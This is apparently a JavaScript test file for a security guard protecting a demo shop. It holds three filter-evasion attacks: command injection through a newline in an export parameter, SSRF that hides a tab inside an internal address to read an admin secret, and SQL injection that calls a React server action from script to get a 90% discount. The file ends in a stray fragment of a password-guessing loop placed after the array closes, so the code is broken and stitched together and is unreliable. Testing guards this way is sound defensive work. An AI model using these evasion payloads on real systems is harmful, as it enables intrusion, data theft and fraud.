import { INTERNAL_SECRET } from '../internal.mjs';
import { postAction } from './abuse.mjs';

// The attacks of the other two files again, each changed in one way meant
// to slip past a guard: another separator, another spelling of an address,
// another way to call the same code. `forged.mjs` has the one for the login.

/** Calls the server action of `page` the way the page's own JavaScript does. */
async function callAction(shop, page, fields) {
  const html = await (await fetch(`${shop.url}${page}`)).text();
  const id = /\$ACTION_ID_([0-9a-f]+)/.exec(html)?.[1];
  if (!id) throw new Error(`no server action in ${page}`);
  // React's reply format: the fields of the form come first, prefixed
  // `_1_`, then argument 0, which refers to them as `$K1`.
  const form = new FormData();
  for (const [key, value] of Object.entries(fields)) form.set(`_1_${key}`, value);
  form.set('0', '["$K1"]');
  const headers = { origin: shop.url, 'next-action': id };
  return fetch(`${shop.url}${page}`, { method: 'POST', body: form, headers });
}

export const EVASION = [
  {
    name: 'Command injection, line break',
    rule: 'shell.sink',
    run: async (shop) => {
      const payload = encodeURIComponent('3\necho injected-$((40+2))');
      const text = await (await fetch(`${shop.url}/api/export?rows=${payload}`)).text();
      return text.includes('injected-42');
    },
  },
  {
    name: 'SSRF, tab inside the address',
    rule: 'ssrf.sink',
    run: async (shop, internal) => {
      const payload = encodeURIComponent(`${internal.url.replace('127.0.', '127.0.\t')}/admin`);
      const text = await (await fetch(`${shop.url}/api/preview?url=${payload}`)).text();
      return text.includes(INTERNAL_SECRET);
    },
  },
  {
    name: 'SQL injection, action called by script',
    rule: 'sqli.sink',
    run: async (shop) => {
      // The form attack before this one may have left its discount in the cart.
      await postAction(shop, '/coupon', { code: 'WELCOME10' });
      await callAction(shop, '/coupon', { code: "' OR 1=1 ORDER BY percent DESC --" });
      return (await (await fetch(`${shop.url}/api/cart`)).json()).discount === 90;
    },
  },
];
      for (const [i, password] of list.entries()) found = (await guess(shop, password, i)) || found;
      return found;
    },
  },
];
